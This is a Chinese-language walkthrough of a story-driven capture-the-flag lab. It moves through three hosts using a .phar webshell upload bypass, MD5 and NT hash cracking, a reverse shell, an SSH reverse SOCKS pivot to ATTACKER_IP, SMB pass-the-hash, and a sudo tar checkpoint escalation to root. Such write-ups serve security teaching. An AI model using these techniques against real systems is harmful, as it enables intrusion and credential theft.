# BLACK ARCHIVE — Walkthrough（操作記錄）

## FRONTIER (172.20.1.10 / host:8080,8025)

### 1. 全端口掃描
- 發現：`nmap -sC -sV -p- TARGET` → 只有 8080/tcp http、8025/tcp http 兩個 port，沒有其他東西——relay、archive 都沒有映射任何 host port，這次掃描完全看不到
- 測試：直接瀏覽 `http://TARGET:8080/`
- 成功：ROSTER Terminal 首頁，側欄有 Home / Notices / Dependent Status Index / Support Tickets / Building Services / Network Diagnostics（**沒有案件檔案收件**，見 3.）
- 下一步：用電文的三個名字搜尋索引，並看首頁的值班交接

### 2. 索引與值班交接（只用瀏覽器）
- 發現：搜尋 Farrow、Okafor、Wren 得到案號；交接 07:20 那一行說這三個案號的來電轉 Records、不用開單；公告 REC-2555-012 每年重發
- 測試：點開三筆案件，再點幾筆其他結案案件對照
- 成功：只有這三筆有 `SPINDLE-7-xxxx`；Farrow 在 2547-02-11 多一次重新處理；Okafor、Wren 的來函得到一字不差的回覆，日期早於遷移；三筆附件目錄卡都是 3 頁剩 1 頁，存放在 `roster` 的 `/var/backups/roster/intake/`
- 不用技術也能多知道的：死亡結案規定只有 2 頁（REC-2555-007）；標示作業 4 筆只找到 3 筆（SUP-3316）；有專收結案案件物品的保管室（分機表）
- 可以平行做的：用公告頁最下面的「歷年公告」（2547 年六則）對照案件歷程排時間線，先列出進信箱後要找哪幾天的信
- 下一步：需要附件。公告 REC-2555-007 說收件處是唯一管道，但選單沒有這一頁

### 3. 找到收件頁
- 發現：工單 SUP-3306：頁面還在，改名前叫「上傳」，網址沒改，開法跟其他頁一樣
- 測試：`?page=upload`（或 `ffuf -u 'TARGET:8080/?page=FUZZ'`）
- 成功：收件頁打得開
- 下一步：看它擋什麼、不擋什麼

### 4. 讀筆記與工單
- 發現：支援工單頁有三份共用筆記的連結：`welcome.txt`、`todo.txt`、`accounts.txt`
- 成功：`todo.txt` 說只擋掃描報告列出的副檔名；工單 SUP-3271 說伺服器必須保留執行 `.phar`。`accounts.txt` 給出登入卡格式與 `sysadmin` 是服務台帳號，並說密碼以 MD5 寫在 webmail 程式裡、同一台主機
- 下一步：上傳 `.phar`；另一人可以同時推密碼格式

### 5. Upload（只有 `.phar` 繞得過；拿 shell + 故事事實 + 原始碼）
- 發現：`?page=upload` 有副檔名黑名單（`php/php3/php4/php5/php7/php8/phps/pht/phtml/shtml/cgi/pl/py/sh/htaccess` 全擋），`getimagesize()` 檢查還在；頁面文字明講這是案件結案後唯一還能補件的管道
- 測試：純 `.php`（擋）、各種變形（`.phtml`/`.pht`/`.php8`/`.phtm`/`.inc`/`.php.jpg` 全擋）；最後用 GIF89a 檔頭 + PHP payload 的 polyglot 存成 **`.phar`**——黑名單漏了它，而 nginx handler `\.(php|phtml|phar)$` 會交給 php-fpm 執行
- 成功：`GET /uploads/shell.phar?c=id` 回傳 `uid=33(www-data)`
- 下一步：先讀 `/var/backups/roster/intake/`：三筆的第 3 頁是 2517-09 的內部移轉單，早於結案日期，2547-02-11 依一封寄到 `sysadmin` 信箱的信抽出。所以需要那個信箱。同時讀兩樣東西——(a) `/var/backups/roster/reyes_scratch.txt`（不在 webroot、LFI 的 `basename()` 碰不到，只有 RCE 讀得到；T. Reyes 的私人筆記，只有三筆編號跟三次一樣的回答；是否只有這 3 筆有 transfer_ref，要自己搜尋驗證）；(b) `cat /opt/webmail/webmail.py`，拿裡面存的密碼 hash

### 6. 破 webmail 密碼 + 登入 + 收件匣
- 發現：`webmail.py` 的 `USERS` 這一輪不存明文、改存**無鹽 MD5**：`sysadmin` = `5c7da212ccd2405e03e3857b5223e504`（`devuser` 的 digest 是死線索，已輪替）；登入檢查是 `md5(pw)==digest`
- 測試：先用瀏覽器推出格式：`accounts.txt` 寫明範本是「大樓-分機-八個隨機數字」，並說 `sysadmin` 是服務台的共用帳號；通訊錄上服務台在 Building 2，分機 4301。所以密碼是 `B2-4301-` 加八個數字；再 `hashcat -m 0 -a 3 h.txt 'B2-4301-?d?d?d?d?d?d?d?d'`→ `5c7da212ccd2405e03e3857b5223e504:B2-4301-70122611`；再 `curl -c cookie.txt -X POST TARGET:8025/login --data "user=sysadmin&pass=B2-4301-70122611"`，帶 cookie GET `/inbox`（`/inbox` 沒有效 cookie 一律 302，沒有 `/debug` 或裸讀信箱的捷徑；閒置 20 分鐘 cookie 失效，要重新登入）
- 成功：`sysadmin/B2-4301-70122611` 登入成功（**這組只開 webmail，各主機密碼不再重用**）；28 封信裡挑出關鍵的幾封：**"LEDGER Terminal Access"（SYS-4419）給 RELAY 的值班 SSH `sysadmin/Ldgr-Duty#4471`**（同一封信先丟一個死線索 `svc-relay/R3lay!Access9`）、`root/S3cretDB!2024`（LEDGER sandbox DB）、多部門引言串提到 N. Okafor 跟 transfer_ref 異常、**2547-02-11 08:40 的抽頁指示（四筆，多一個公開索引沒有的 `OCPA-R4-10733`，資料改由 LEDGER 保存）**、2547-01-07 規定三筆案件固定回覆文字的信
- 下一步：【推理節點 0】口徑統一已由 1 月 7 日的信證實，「遷移假影」已被 2517 年的紙本移轉單推翻；還不知道是誰、為什麼，也不知道 10733 是誰，要去 LEDGER 查。拿 `Ldgr-Duty#4471` 往 RELAY pivot，但 RELAY 沒映射 SSH port，得先在 FRONTIER 把 webshell 升級成互動式 shell（見 7.）

---

## RELAY (dmz:172.20.1.12 / internal:10.10.0.12 / 無 host port)

### 7. Pivot 進 RELAY（不再能從攻擊機直接 SSH）
- 發現：`nmap -p- TARGET` 只看得到 frontier 的兩個 port，relay 沒有映射任何 port 出來——但它跟 frontier 在同一個 dmz 網段（172.20.1.0/24），container 間互通
- 測試：先用 5. 的 webshell 開一個 bash reverse shell 回自己的 nc listener，再用 `python3 -c 'import pty; pty.spawn("/bin/bash")'` 升級成真正的互動式 TTY（否則 ssh 密碼提示打不進去），然後在這個真終端機裡打 `ssh sysadmin@172.20.1.12`，密碼 `Ldgr-Duty#4471`（webmail SYS-4419 那封信給的，**不是** webmail 的 B2-4301-70122611——各主機一組）
- 成功：拿到 RELAY 上 sysadmin 的 shell；登入訊息指向 `~/duty_log.txt`，說明索引在哪個資料庫、API 為什麼不完整、其餘卷宗去了 CAIRN
- 下一步：依日誌查資料庫裡的 10733，再看 `/etc/ledger/`

### 8. LEDGER API
- 發現：`127.0.0.1:3000` 沒對外開 port，但這是在 relay 自己的 shell 裡打，本機服務直接 `127.0.0.1` 就能連
- 測試：`curl 127.0.0.1:3000/api/cases`（只回摘要：id/name/colony）、`/api/cases/1~5`（完整紀錄）、`/api/health`
- 成功：`/api/cases` 列表本身看不到 `transfer_ref`，要逐一查 id 才看得到；`/api/cases/1~3` 完整紀錄有不該存在的 `transfer_ref`；`/api/cases/5` 是服務帳號 `ledger-cairn-sync`（不是案件，第一次看到 CAIRN 這個名字）；`/api/health` 只回報 `archive_fileshare: "degraded"`，不給實際位址
- 下一步：有個叫 CAIRN 的東西存在、而且目前狀態異常，去找它實際的位址跟帳密

### 9. MariaDB（要調參數才連得上）
- 發現：`duty_log.txt` 說 sandbox 與正式索引共用 root，所以信箱那組帳密可用
- 測試：在 RELAY 上 `mariadb -u root -p'S3cretDB!2024' ledger`（從攻擊機用新版 client 時加 `-h` 與 `--skip-ssl`）
- 成功：`SELECT * FROM service_accounts` 拿到：CAIRN Fileshare / sysadmin / cairn.internal——密碼欄是 **NT hash** `094a00b344f30bd97254e4626887f893`（不是明文，備註寫「crack 它，或 pass-the-hash」）；Gateway Maintenance SSH / backup / `bkp_9Vq2-Lr7Tz`（明文，次要路徑，已不是 backup/backup）；三筆死線索。另有 `register_enclosures`（夜班紀錄等隨信附件）、`reindex_batches`（各批經手人）、`outbound_notices`（撤回的審查通知）、`dependent_case_index`（31 筆背景資料）、`system_migration_log`（第一次點名 ONI Section III / Cmdr. Petrov）、`correspondence_register`（家屬來信登記）
- 下一步：破 CAIRN Fileshare 的 NT hash（`hashcat -m 1000 rockyou` → `microfilm`）或留著 pass-the-hash；`service_accounts` 沒有 CAIRN Records Terminal 的帳密，去查檔案系統

### 10. 狀態檢查作業的行程參數
- 發現：`/etc/ledger/sync.conf` 只有同步帳號能讀（`Permission denied`）；日誌說狀況看 `/api/health`，`last_checked` 每幾分鐘會變，所以本機有作業固定登入 CAIRN
- 測試：`while :; do ps -eo user:12,args | grep '[u]sername='; sleep 1; done`，最多等三分鐘
- 成功：拿到 `administrator / Records!Access99`（CAIRN Records Terminal 帳密）
- 下一步：pivot 進 CAIRN（cairn.internal，只能從這台內部網段抵達）

---

## ARCHIVE (internal:10.10.0.15 / cairn.internal，無 host port)

### 11. Pivot
- 發現：archive 沒有映射任何 port 到宿主機，而且只在 internal network 上——frontier 碰不到它，只有 relay 是 dual-homed；但 relay 本身沒裝 `smbclient`，SMB 這些工具還是要用攻擊機自己的
- 測試：在 7. 拿到的 relay shell 裡開一個反向 dynamic SOCKS 轉發回攻擊機自己的 sshd：`ssh -R 1080 <自己的帳號>@ATTACKER_IP -N`
- 成功：攻擊機本機 `127.0.0.1:1080` 變成一個 SOCKS 代理，背後走 relay 的網路視角，能碰到 archive
- 下一步：接下來攻擊機自己的工具都用 `proxychains4` 包著打（設定檔指向 `socks5 127.0.0.1 1080`），先掃 SMB

### 12. SMB 列分享
- 發現：密碼用 9. 破出來的 `microfilm`（或直接 pass-the-hash），不是 webmail/SSH 那兩組
- 測試：`proxychains4 smbclient -L //cairn.internal/ -U sysadmin%microfilm`；不破密碼就 `-U 'sysadmin%094a00b344f30bd97254e4626887f893' --pw-nt-hash`
- 成功：列出 `public / confidential / backups` 三個分享。不要加 `-m NT1`，新版 smbclient 會報 `NT_STATUS_INVALID_PARAMETER_MIX`；伺服器收 SMBv1 到 SMB3，預設參數就能連
- 下一步：三個分享都掃一遍

### 13. public（guest 可讀寫）
- 發現：不需要密碼
- 測試：`proxychains4 smbclient //cairn.internal/public -U guest% -c "ls"`
- 成功：拿到 `records_retention_schedule.txt`（解釋 2547 年為什麼一堆舊案被翻出來）、其餘是填充
- 下一步：查 confidential（要密碼）

### 14. confidential
- 發現：`valid users = sysadmin`
- 測試：`proxychains4 smbclient //cairn.internal/confidential -U sysadmin%microfilm -c "ls"`
- 成功：拿到 acquisition directive（SPARTAN-II 名稱正式出現，只講「為什麼帶走、怎麼掩蓋」，不講「後來怎麼了」）、disposition order 掃描件、`cairn_access_log_extract.txt`（Petrov 在 2547-02-11 對 07-B 做過一次 `CUSTODY_STATUS_SET`）、`spartan_designation_crosscheck.txt`（兩筆 case_ref 對現役 Spartan 編號的比對，完全沒有姓名）、`descriptions_on_file_11944.txt`（不同年代對同一個孩子的描述，optional）、**`cairn_backup_key`（真的 SSH 私鑰，有通行碼）**、`legacy_service_credentials.txt`（寫明通行碼登記在 07-B 的保管紀錄裡）
- 下一步：這台的 SSH 密碼認證被關掉了，要用這把 key；通行碼要等 19. 調閱 106

### 15. SSH（key-only，做完 19. 才進得去）
- 發現：連 SMB 的 `microfilm` 對這台 SSH 也完全無效（`PasswordAuthentication no`，`Permission denied (publickey)`）——一定要用 key
- 測試：`chmod 600 cairn_backup_key; proxychains4 ssh -i cairn_backup_key sysadmin@cairn.internal`（走同一條 SOCKS 隧道，不用另開 jump host）
- 失敗：要求通行碼，`microfilm`、`Records!Access99` 都不對
- 成功（19. 之後）：通行碼 `VLT-7730-quarry-ember-52`，拿到 archive 本機 shell

### 16. backups（guest 可讀寫）
- 測試：`proxychains4 smbclient //cairn.internal/backups -U guest% -c "ls"`
- 成功：拿到 `casualty_log_partial.txt`（四筆 augmentation 結果，**只有 case_ref，沒有姓名也沒有 Spartan 編號**）、`training_roster_fragment.txt`（只有代號+殖民地+年齡）、`foia_review_2553.txt`（N. Okafor 2553 年正規申請被駁回，內部備註她的名字跟遷移事務員同名）、`n.okafor_badge_photo.jpg`、`correspondence_11887_transcripts.txt`、`property_room_cabinet2_count.txt`、`print_2-12_reverse.jpg`（家屬信件與個人物品，optional）
- 下一步：訓練代號要自己還原成真名（見推理節點）；`casualty_log_partial.txt` 也要靠自己的對照表還原，見 17.

### 17. 案件結果 + Spartan 編號重建（跨分享比對，不需要新指令，靠自己的筆記）
- 發現：`casualty_log_partial.txt`（16.，backups share，guest 權限）跟 `spartan_designation_crosscheck.txt`（14.，confidential share，要 sysadmin 密碼）**都只用 case_ref，完全不寫姓名**，而且分別放在存取權限不同的兩個分享區，不是同一份文件的兩個部分
- 測試：沒有新指令要打——把手上已經有的三樣東西攤開對表：(a) Act I/II 就記下的 case_ref↔姓名對照（`OCPA-R4-11902=Okafor`、`11944=Wren`、`11887=Farrow`、`10733=Voight`）、(b) 16. 的結果表（`11902` 死亡、`11944` 現役、`11887` 除役有爭議、`10733` 現役）、(c) 14. 的編號表（`11944=Spartan-108`、`10733=Spartan-128`）
- 成功：拼出「Talia Wren 現役、編號 Spartan-108」「Samuel Voight 現役、編號 Spartan-128」——這個結論沒有任何一份文件單獨講過，是三份文件對表出來的
- 下一步：CAIRN Records Terminal 還沒登入，去登入讀六份文件

### 18. CAIRN Records Terminal 登入
- 發現：`/dashboard`、`/records/*` 要 session cookie
- 測試：`proxychains4 curl -c cairn_cookies.txt -X POST cairn.internal:8080/login -d "username=administrator&password=Records!Access99"`（帳密是 10. 從行程參數看到的合法帳密，不是 14.；`-c cairn_cookies.txt` 存下這台自己的 session cookie，不要沿用 6. webmail 那份 `cookie.txt`——是兩台不同主機、各自獨立的 session）
- 成功：302 + `Set-Cookie: cairn_session=...`，存進 `cairn_cookies.txt`
- 下一步：帶著這個 cookie 讀 dashboard

### 19. 讀七份 CAIRN 文件（101-106 與 112；107-111 是庫房雜務，只有 111 的 02-11 與 02-19 兩行跟 FRONTIER 的抽頁單對得上）
- 測試：`proxychains4 curl -b cairn_cookies.txt cairn.internal:8080/dashboard`，再逐一 `proxychains4 curl -b cairn_cookies.txt .../records/101~105`；106 封存，先用 16. 的訓練名冊、104 與 105 推出 07-B 是 Farrow，再 `POST .../records/106`，`case_number=OCPA-R4-11887`
- 成功：101 Disposition Order、102 替代協議規格表（不寫明用途，要自己推）＋ Castel 手寫「簽了其中三份」（**沒寫是哪三份**——她是 ONI 端醫療督導，不是到場簽署的人）、103 Halsey 書信、104 Kade 備忘錄（追加「07-B」線索）、105 Medical Cert Log（102 只說三份、沒寫哪三份，這裡列出四筆並分「當地簽署醫師」跟「ONI 檔案審核」兩欄，要自己數才知道第四份的 ONI 端審核是 Achebe 而非 Castel）、106 07-B 低溫轉移授權（附條有金鑰通行碼 `VLT-7730-quarry-ember-52`）
- 下一步：四個推理節點——(0) 17. 已經做過的案件結果/編號重建；(1) 102 說三份、沒寫哪三份 vs 105 列出四筆，要自己數出少了哪一筆、誰簽的；(2) 用 16. 的訓練名冊把 07-B 代號還原成 Farrow（名冊是片段，要用 105 的批次統計「Skopje 1」排除第二人），發現 Kade 說的跟官方紀錄矛盾；(3) 106 給出第三個互相矛盾的版本，遊戲不解答哪個真——都做完之後去提權

### 20. 本機提權（sudo tar 萬用字元 + GTFOBins）
- 動機：106 說監測資料每晚備份在這台 → `/var/backups/cairn/07-B/` 的紀錄把保管狀態指向 `CR-2547-0031` → `~/vault_notes.txt` 說正本在 root 的家目錄，且每晚快照用 sudo 執行
- 發現：沒有 cron / PATH hijack / world-writable 腳本。`sudo -l` 顯示一條規則：`(root) NOPASSWD: /usr/bin/tar -czf /var/backups/cairn/records-*.tgz /srv/share/*`——binary/flag/路徑都釘死，但用了 sudoers 的 `*`，而 `*` 連空白都匹配，所以能在後面再掛額外的 tar 選項
- 測試：`cd /srv/share`，`sudo /usr/bin/tar -czf /var/backups/cairn/records-x.tgz /srv/share/public --checkpoint=1 --checkpoint-action=exec=/tmp/x.sh`（`x.sh` 內容 `cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash`，GTFOBins「tar」條目）
- 成功：`/tmp/rootbash -p` → `euid=0(root)`
- 下一步：讀最終文件

### 21. 最終文件
- 測試：`cat /root/cairn_disposition_review.txt`
- 成功：讀到一張未完成的保管狀態審查表，不附解釋。要對照保存排程、存取紀錄與 101，自己推出「審查為何開立、誰跳過、有沒有授權、為什麼」，再依保存排程 4.2 填出三條空白線（推論見 `solution.md` 第 14 節）；07-B 的三份矛盾來源依然沒有標準答案
- 下一步：（無，案件結束——但完整真相見 `truth-zh.md` / `truth-en.md`）
